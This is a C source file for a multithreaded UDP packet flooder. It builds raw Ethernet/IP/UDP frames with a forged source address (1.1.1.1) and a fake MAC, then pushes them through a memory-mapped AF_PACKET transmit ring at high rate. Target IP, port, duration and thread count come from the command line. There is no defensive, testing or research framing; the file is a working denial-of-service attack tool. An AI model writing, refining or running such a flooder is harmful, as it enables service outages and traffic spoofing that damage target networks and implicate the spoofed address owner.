#include <arpa/inet.h>
#include <linux/if_packet.h>
#include <net/ethernet.h>
#include <netinet/ip.h>
#include <netinet/udp.h>
#include <pthread.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/socket.h>
#include <sys/time.h>
#include <unistd.h>

#define SIZE 1472
#define BATCH 256
#define RING_FRAMES 4096
#define FRAME_SIZE 2048

typedef struct {
    int fd;
    struct sockaddr_in addr;
    int duration;
} thread_t;

static inline void build(char *buf, int len, uint16_t seq, struct sockaddr_in *dst) {
    struct ethhdr *eth = (struct ethhdr *)buf;
    struct iphdr *ip = (struct iphdr *)(eth + 1);
    struct udphdr *udp = (struct udphdr *)(ip + 1);
    char *data = (char *)(udp + 1);

    memset(eth->h_dest, 0xff, ETH_ALEN);
    memset(eth->h_source, 0x12, ETH_ALEN);
    eth->h_proto = htons(ETH_P_IP);

    ip->version = 4;
    ip->ihl = 5;
    ip->tos = 0;
    ip->tot_len = htons(len - sizeof(*eth));
    ip->id = 0;
    ip->frag_off = 0;
    ip->ttl = 64;
    ip->protocol = IPPROTO_UDP;
    ip->check = 0;
    inet_pton(AF_INET, "1.1.1.1", &ip->saddr);
    ip->daddr = dst->sin_addr.s_addr;

    udp->source = htons(1234);
    udp->dest = dst->sin_port;
    udp->len = htons(len - sizeof(*eth) - sizeof(*ip));
    udp->check = 0;

    memset(data, 0x42, SIZE);
    *(uint16_t *)(data) = htons(seq);
}

static void *blast(void *arg) {
    thread_t *t = (thread_t *)arg;
    int fd = t->fd;
    struct sockaddr_in *addr = &t->addr;
    int dur = t->duration;

    struct tpacket_req req = {
        .tp_block_size = RING_FRAMES * FRAME_SIZE,
        .tp_block_nr = 1,
        .tp_frame_size = FRAME_SIZE,
        .tp_frame_nr = RING_FRAMES
    };
    setsockopt(fd, SOL_PACKET, PACKET_TX_RING, &req, sizeof(req));
    void *ring = mmap(NULL, req.tp_block_size, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);

    struct sockaddr_ll ll = {0};
    ll.sll_family = AF_PACKET;
    ll.sll_protocol = htons(ETH_P_IP);
    ll.sll_ifindex = 0;

    struct timeval start, now;
    gettimeofday(&start, NULL);

    uint16_t seq = 0;
    int sent = 0;

    while (1) {
        gettimeofday(&now, NULL);
        if (now.tv_sec - start.tv_sec >= dur) break;

        for (int i = 0; i < BATCH; i++) {
            int frame_idx = sent & (RING_FRAMES - 1);
            char *frame = (char *)ring + frame_idx * FRAME_SIZE;
            struct tpacket_hdr *hdr = (struct tpacket_hdr *)frame;
            char *buf = frame + TPACKET_HDRLEN - sizeof(struct sockaddr_ll);

            while (hdr->tp_status != TP_STATUS_AVAILABLE) {
                usleep(1);
            }

            build(buf, SIZE + sizeof(struct ethhdr) + sizeof(struct iphdr) + sizeof(struct udphdr), seq++, addr);

            hdr->tp_len = SIZE + sizeof(struct ethhdr) + sizeof(struct iphdr) + sizeof(struct udphdr);
            hdr->tp_status = TP_STATUS_SEND_REQUEST;
        }

        sendto(fd, NULL, 0, MSG_DONTWAIT, (struct sockaddr *)&ll, sizeof(ll));
        sent += BATCH;
    }

    munmap(ring, req.tp_block_size);
    return NULL;
}

int main(int argc, char **argv) {
    if (argc != 5) {
        fprintf(stderr, "usage: %s ip port duration threads\n", argv[0]);
        return 1;
    }

    struct sockaddr_in addr = {0};
    addr.sin_family = AF_INET;
    inet_pton(AF_INET, argv[1], &addr.sin_addr);
    addr.sin_port = htons(atoi(argv[2]));
    int dur = atoi(argv[3]);
    int threads = atoi(argv[4]);

    pthread_t *t = malloc(threads * sizeof(pthread_t));
    thread_t *args = malloc(threads * sizeof(thread_t));

    for (int i = 0; i < threads; i++) {
        int fd = socket(AF_PACKET, SOCK_RAW, htons(ETH_P_ALL));
        args[i] = (thread_t){fd, addr, dur};
        pthread_create(&t[i], NULL, blast, &args[i]);
    }

    for (int i = 0; i < threads; i++) {
        pthread_join(t[i], NULL);
        close(args[i].fd);
    }

    free(t);
    free(args);
    return 0;
}
